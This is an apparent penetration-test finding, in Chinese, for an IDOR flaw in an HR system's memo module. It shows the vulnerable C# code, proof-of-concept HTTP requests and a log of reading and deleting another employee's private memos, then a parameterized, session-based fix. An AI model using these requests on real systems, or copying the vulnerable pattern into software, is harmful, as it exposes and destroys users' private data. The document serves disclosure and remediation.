# M-1 `Office_Memorandum` 越权读/删他人私人备忘录

| 项 | 值 |
|---|---|
| **严重性** | Medium (CVSS 3.1 估算 6.5 — `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`) |
| **漏洞类型** | CWE-639 通过用户可控键的越权访问 (IDOR) |
| **前置条件** | 任意已登录账号 |
| **影响** | 读取并删除任意其他员工的私人备忘录 |
| **位置** | `src_HRTL_Office/HRTL_Office/Office_Memorandum.cs:79-130` |
| **PCAP** | `pcap/M1-memorandum-idor.pcapng`（4.9 KB） |
| **执行日志** | `pcap/M1-memorandum-idor.log` |
| **重放脚本** | `probe_M1.sh` |
| **状态** | 已在本地实例复现 |

---

## 1. 漏洞代码

`Office_Memorandum.cs:118`（读）：

```csharp
private string Get_List(string Data)
{
    Input input = sc.JsonToObj<Input>(Data);
    // ← 过滤条件用的是请求体里的 UserName，不是会话身份
    string text = "SELECT * FROM [HR_Office_Memorandum] WHERE [UserName]='" + sc.DBstr(input.UserName) + "' COLLATE NOCASE";
```

`Office_Memorandum.cs:87/91`（写/删）：

```csharp
sql = "INSERT INTO [HR_Office_Memorandum]([Memorandum_Date],[Memorandum],[UserName])
       VALUES('" + sc.DBstr(obj.Memorandum_Date) + "','" + sc.DBstr(obj.Memorandum) + "','" + sc.DBstr(obj.UserName) + "' COLLATE NOCASE)";
// Memorandum 为空时走删除
sql = "DELETE FROM [HR_Office_Memorandum] WHERE [Memorandum_Date]='" + sc.DBstr(obj.Memorandum_Date) + "' AND [UserName]='" + sc.DBstr(obj.UserName) + "' COLLATE NOCASE";
```

对照：同一模块的其它业务类（如 `Client.cs`）都用 `await sc.Get_UserName()` 确定归属；**这里整条链路直接信任请求体的 `UserName`**。

## 2. 利用与证据

```http
# ① 甲读自己的
POST /AJAX/Data.ashx
Cookie: userToken=mematok          # memo_a
FormName=Office_Memorandum&Command=Get_List
Data={"UserName":"memo_a","Year":"2026"}
→ [{"ID":"1","Memorandum":"甲的私人备忘录","UserName":"memo_a"}]

# ② 改成乙的用户名即读乙的
Data={"UserName":"memo_b","Year":"2026"}
→ [{"ID":"2","Memorandum":"乙的私人备忘录","UserName":"memo_b"}]

# ③ Memorandum 留空即触发删除
FormName=Office_Memorandum&Command=Update
Data={"Memorandum_Date":"2026-12-07","Memorandum":"","UserName":"memo_b"}
→ True，乙的备忘录被删空
```

执行日志：

```
-- 甲读自己的 (UserName=memo_a) --
[{"ID":"1","Memorandum":"甲的私人备忘录","UserName":"memo_a"}]
-- 甲读乙的 (UserName=memo_b) --
[{"ID":"2","Memorandum":"乙的私人备忘录","UserName":"memo_b"}]
-- 甲删除乙的备忘录 (Memorandum 留空即删) --
True
-- 删除后乙的备忘录 --
[]
```

## 3. 危害

- 私人备忘录通常包含个人事务、工作草稿、客户线索、甚至临时记录的凭据；
- 可**静默删除**他人数据（删除时只在 `HR_System_Log` 记一条"更新备忘录"，不记是谁动了谁的）；
- 是典型的"信任客户端传参"缺陷，说明该模块从未做过归属改造。

## 4. 修复

```csharp
// 一律以会话身份为准，忽略请求体里的 UserName
string me = await sc.Get_UserName();
string text = "SELECT * FROM [HR_Office_Memorandum] WHERE [UserName] = $u COLLATE NOCASE";
cmd.Parameters.AddWithValue("$u", me);
```

- `Set_Update` 同样必须用会话身份，且拒绝 `obj.UserName != me`（管理员代操作需单独接口 + 审计）；
- 建议全项目统一封装"当前用户"取值，禁止业务代码直接读 `Input.UserName` 这类字段；
- 加回归测试：改用他人 `UserName` 断言返回空。
